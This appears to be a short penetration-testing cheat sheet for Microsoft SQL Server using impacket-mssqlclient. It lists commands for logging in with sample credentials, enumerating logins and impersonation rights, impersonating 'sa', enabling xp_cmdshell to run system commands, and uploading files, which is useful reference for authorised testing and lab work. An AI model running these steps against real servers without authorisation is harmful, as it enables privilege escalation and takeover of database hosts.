# mssql

_Port: 1433_

## Service Usage

basic sign-in, will prompt for password
```bash
impacket-mssqlclient $user:$pw@$ip
```

Login using Windows credentials
```bash
impacket-mssqlclient tony:Password@11@192.168.0.25 -windows-auth
```

## Using impacket-mssqlclient tools

enummerate dbs (is_trustworthy_on = 1 means you can execute code as the db owner)
```bash
enum_db
```

enumerate owners of dbs
```bash
enum_owner
```

enumerate sever-level logins (sysadmin 1 means highest level)
```bash
enum_logins
```

Show logins that can be impersonated this can allow for privesc
```bash
enum_impersonate
```

linked servers are another good attack vector
```bash
enum_links
```

login as another user
```bash
exec_as_login sa
```

enable rce
```bash
enable_xp_cmdshell
```

run commands
```bash
xp_cmdshell ipconfig
```

browse filesystem
```bash
xp_dirtree c:\\users
```

upload a file to the server
```bash
upload /root/dict.txt c:\\temp\\dict.txt
```
